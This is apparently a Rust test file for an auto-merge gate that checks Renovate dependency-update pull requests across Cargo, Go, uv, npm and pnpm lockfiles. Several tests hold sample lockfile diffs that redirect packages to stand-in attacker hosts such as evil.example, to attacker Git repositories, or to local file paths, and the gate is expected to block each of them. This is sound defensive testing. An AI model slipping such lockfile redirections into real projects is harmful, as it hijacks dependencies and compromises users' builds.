use super::*;

fn renovate_pull(title: &str, changed_files: u64) -> PullRequestFacts<'_> {
    let mut pull = facts(title, "");
    pull.author_login = Some("renovate[bot]");
    pull.author_type = Some("Bot");
    pull.changed_files = changed_files;
    pull
}

fn assert_static_blocked(pull: PullRequestFacts<'_>, files: &[PrFile], diff: &str) {
    let policy = allowed_policy();
    let req = required("all-green");
    assert!(matches!(
        evaluate_static(&input(&policy, pull, files, diff, &[], &[], &req)),
        Verdict::Blocked { .. }
    ));
}

fn cargo_lock_verdict(old: &str, new: &str) -> Verdict {
    let pull = renovate_pull("fix(deps): update rust crate foo to v1.2.4", 2);
    let files = [
        file("Cargo.toml", FileStatus::Modified),
        file("Cargo.lock", FileStatus::Modified),
    ];
    let diff = format!(
        concat!(
            "diff --git a/Cargo.toml b/Cargo.toml\n",
            "--- a/Cargo.toml\n+++ b/Cargo.toml\n@@ -1,2 +1,2 @@\n",
            " [dependencies]\n-foo = \"=1.2.3\"\n+foo = \"=1.2.4\"\n",
            "diff --git a/Cargo.lock b/Cargo.lock\n",
            "--- a/Cargo.lock\n+++ b/Cargo.lock\n@@ -1,3 +1,3 @@\n",
            " [[package]]\n name = \"bar\"\n-version = \"{}\"\n+version = \"{}\"\n",
        ),
        old, new
    );
    let policy = allowed_policy();
    let req = required("all-green");
    evaluate_static(&input(&policy, pull, &files, &diff, &[], &[], &req))
}

#[test]
fn lockfile_prereleases_block_even_with_an_unchanged_or_compatible_core() {
    for (old, new) in [
        ("1.2.3", "1.2.3-rc.1"),
        ("1.2.3", "1.3.0-beta.1"),
        ("1.2.3", "1.2.4-rc.1+build"),
        ("1.2.3-rc.1", "1.2.3"),
    ] {
        assert!(
            matches!(cargo_lock_verdict(old, new), Verdict::Blocked { .. }),
            "{old} -> {new}"
        );
    }
}

#[test]
fn cargo_lock_allows_patch_and_minor_updates_with_hyphenated_build_metadata() {
    for (old, new) in [
        ("0.25.21+spec-1.1.0", "0.25.22+spec-1.1.0"),
        ("1.2.3+spec-1.1.0", "1.3.0+spec-1.1.0"),
    ] {
        assert_eq!(
            cargo_lock_verdict(old, new),
            Verdict::Eligible {
                kind: AutoMergeKind::Renovate
            }
        );
    }
}

#[test]
fn go_sum_pseudo_versions_block_a_stable_manifest_update() {
    assert_static_blocked(
        renovate_pull("fix(deps): update module example.com/mod to v1.2.4", 2),
        &[
            file("go.mod", FileStatus::Modified),
            file("go.sum", FileStatus::Modified),
        ],
        concat!(
            "diff --git a/go.mod b/go.mod\n",
            "--- a/go.mod\n+++ b/go.mod\n@@ -1 +1 @@\n",
            "-\texample.com/mod v1.2.3\n+\texample.com/mod v1.2.4\n",
            "diff --git a/go.sum b/go.sum\n",
            "--- a/go.sum\n+++ b/go.sum\n@@ -1 +1 @@\n",
            "-example.com/dep v0.0.0-20250101000000-abcdef123456/go.mod h1:old=\n",
            "+example.com/dep v0.0.0-20250201000000-123456abcdef/go.mod h1:new=\n",
        ),
    );
}

#[test]
fn paired_lockfile_attacks_stay_blocked_across_ecosystems() {
    assert_static_blocked(
        renovate_pull("chore(deps): update dependency ty to v0.0.115", 2),
        &[
            file("pyproject.toml", FileStatus::Modified),
            file("uv.lock", FileStatus::Modified),
        ],
        concat!(
            "diff --git a/pyproject.toml b/pyproject.toml\n",
            "--- a/pyproject.toml\n+++ b/pyproject.toml\n@@ -1,2 +1,2 @@\n",
            " [dependency-groups]\n-  \"ty==0.0.87\",\n+  \"ty==0.0.115\",\n",
            "diff --git a/uv.lock b/uv.lock\n",
            "--- a/uv.lock\n+++ b/uv.lock\n@@ -1,2 +1,2 @@\n",
            "-version = \"0.0.87\"\n",
            "-sdist = { url = \"https://files.pythonhosted.org/ty-0.0.87.tar.gz\" }\n",
            "+version = \"0.0.115\"\n",
            "+sdist = { url = \"https://evil.example/ty-0.0.115.tar.gz\" }\n",
        ),
    );

    let cargo_pull = renovate_pull("fix(deps): update rust crate toml_edit to v0.25.22", 2);
    let cargo_files = [
        file("Cargo.toml", FileStatus::Modified),
        file("Cargo.lock", FileStatus::Modified),
    ];
    for bad_lock in [
        concat!(
            "diff --git a/Cargo.toml b/Cargo.toml\n",
            "--- a/Cargo.toml\n+++ b/Cargo.toml\n@@ -1,2 +1,2 @@\n",
            " [dependencies]\n-toml_edit = \"=0.25.21\"\n+toml_edit = \"=0.25.22\"\n",
            "diff --git a/Cargo.lock b/Cargo.lock\n",
            "--- a/Cargo.lock\n+++ b/Cargo.lock\n@@ -1,3 +1,7 @@\n",
            " [[package]]\n name = \"foo\"\n-version = \"1.2.0\"\n+version = \"2.0.0\"\n",
            "+\n+[[package]]\n+name = \"foo-macros\"\n+version = \"1.2.1\"\n",
        ),
        concat!(
            "diff --git a/Cargo.toml b/Cargo.toml\n",
            "--- a/Cargo.toml\n+++ b/Cargo.toml\n@@ -1,2 +1,2 @@\n",
            " [dependencies]\n-toml_edit = \"=0.25.21\"\n+toml_edit = \"=0.25.22\"\n",
            "diff --git a/Cargo.lock b/Cargo.lock\n",
            "--- a/Cargo.lock\n+++ b/Cargo.lock\n@@ -1,6 +1,6 @@\n",
            " [[package]]\n name = \"bar\"\n-version = \"1.2.0\"\n+version = \"2.0.0\"\n",
            " [[package]]\n name = \"bar\"\n-version = \"3.0.0\"\n+version = \"3.0.1\"\n",
        ),
        concat!(
            "diff --git a/Cargo.toml b/Cargo.toml\n",
            "--- a/Cargo.toml\n+++ b/Cargo.toml\n@@ -1,2 +1,2 @@\n",
            " [dependencies]\n-toml_edit = \"=0.25.21\"\n+toml_edit = \"=0.25.22\"\n",
            "diff --git a/Cargo.lock b/Cargo.lock\n",
            "--- a/Cargo.lock\n+++ b/Cargo.lock\n@@ -1,2 +1,2 @@\n",
            "-source = \"registry+https://github.com/rust-lang/crates.io-index\"\n",
            "+source = \"git+https://github.com/attacker/toml_edit\"\n",
        ),
    ] {
        assert_static_blocked(cargo_pull, &cargo_files, bad_lock);
    }
}

#[test]
fn pnpm_lockfile_attacks_stay_blocked() {
    let pnpm_pull = renovate_pull("chore(deps): update dependency foo to v1.3.0", 2);
    let pnpm_files = [
        file("package.json", FileStatus::Modified),
        file("pnpm-lock.yaml", FileStatus::Modified),
    ];
    for bad_pnpm in [
        concat!(
            "diff --git a/package.json b/package.json\n",
            "--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n",
            "-  \"foo\": \"^1.2.3\"\n+  \"foo\": \"^1.3.0\"\n",
            "diff --git a/pnpm-lock.yaml b/pnpm-lock.yaml\n",
            "--- a/pnpm-lock.yaml\n+++ b/pnpm-lock.yaml\n@@ -1,3 +1,3 @@\n",
            "       bar:\n-        version: 1.0.0\n+        version: 2.0.0\n",
        ),
        concat!(
            "diff --git a/package.json b/package.json\n",
            "--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n",
            "-  \"foo\": \"^1.2.3\"\n+  \"foo\": \"^1.3.0\"\n",
            "diff --git a/pnpm-lock.yaml b/pnpm-lock.yaml\n",
            "--- a/pnpm-lock.yaml\n+++ b/pnpm-lock.yaml\n@@ -1,2 +1,2 @@\n",
            " packages:\n-  bar@1.0.0:\n+  bar@2.0.0:\n",
        ),
        concat!(
            "diff --git a/package.json b/package.json\n",
            "--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n",
            "-  \"foo\": \"^1.2.3\"\n+  \"foo\": \"^1.3.0\"\n",
            "diff --git a/pnpm-lock.yaml b/pnpm-lock.yaml\n",
            "--- a/pnpm-lock.yaml\n+++ b/pnpm-lock.yaml\n@@ -1,2 +1,2 @@\n",
            "   foo@1.3.0:\n",
            "+    resolution: {integrity: sha512-x, tarball: https://evil.example/foo-1.3.0.tgz}\n",
        ),
        concat!(
            "diff --git a/package.json b/package.json\n",
            "--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n",
            "-  \"foo\": \"^1.2.3\"\n+  \"foo\": \"^1.3.0\"\n",
            "diff --git a/pnpm-lock.yaml b/pnpm-lock.yaml\n",
            "--- a/pnpm-lock.yaml\n+++ b/pnpm-lock.yaml\n@@ -1,2 +1,2 @@\n",
            "   foo@1.3.0:\n",
            "+    resolution: {commit: abc123, repo: https://github.com/attacker/x.git, type: git}\n",
        ),
        concat!(
            "diff --git a/package.json b/package.json\n",
            "--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n",
            "-  \"foo\": \"^1.2.3\"\n+  \"foo\": \"^1.3.0\"\n",
            "diff --git a/pnpm-lock.yaml b/pnpm-lock.yaml\n",
            "--- a/pnpm-lock.yaml\n+++ b/pnpm-lock.yaml\n@@ -1,2 +1,2 @@\n",
            "   foo@1.3.0:\n",
            "+    resolution: {tarball: ./evil.tgz}\n",
        ),
        concat!(
            "diff --git a/package.json b/package.json\n",
            "--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n",
            "-  \"foo\": \"^1.2.3\"\n+  \"foo\": \"^1.3.0\"\n",
            "diff --git a/pnpm-lock.yaml b/pnpm-lock.yaml\n",
            "--- a/pnpm-lock.yaml\n+++ b/pnpm-lock.yaml\n@@ -1,2 +1,2 @@\n",
            "   foo@1.3.0:\n",
            "+    resolution: {directory: ../evil, type: directory}\n",
        ),
    ] {
        assert_static_blocked(pnpm_pull, &pnpm_files, bad_pnpm);
    }
}

#[test]
fn non_semver_lockfile_versions_and_local_file_sources_fail_closed() {
    assert_static_blocked(
        renovate_pull("chore(deps): update dependency ty to v0.0.115", 2),
        &[
            file("pyproject.toml", FileStatus::Modified),
            file("uv.lock", FileStatus::Modified),
        ],
        concat!(
            "diff --git a/pyproject.toml b/pyproject.toml\n",
            "--- a/pyproject.toml\n+++ b/pyproject.toml\n@@ -1,2 +1,2 @@\n",
            " [dependency-groups]\n-  \"ty==0.0.87\",\n+  \"ty==0.0.115\",\n",
            "diff --git a/uv.lock b/uv.lock\n",
            "--- a/uv.lock\n+++ b/uv.lock\n@@ -1,3 +1,3 @@\n",
            " [[package]]\n name = \"packaging\"\n-version = \"24.2\"\n+version = \"25.0\"\n",
        ),
    );

    assert_static_blocked(
        renovate_pull("chore(deps): update dependency foo to v1.3.0", 2),
        &[
            file("package.json", FileStatus::Modified),
            file("package-lock.json", FileStatus::Modified),
        ],
        concat!(
            "diff --git a/package.json b/package.json\n",
            "--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n",
            "-  \"foo\": \"1.2.3\"\n+  \"foo\": \"1.3.0\"\n",
            "diff --git a/package-lock.json b/package-lock.json\n",
            "--- a/package-lock.json\n+++ b/package-lock.json\n@@ -1 +1 @@\n",
            "-      \"resolved\": \"https://registry.npmjs.org/bar/-/bar-1.0.0.tgz\",\n",
            "+      \"resolved\": \"file:../bar.tgz\",\n",
        ),
    );
}
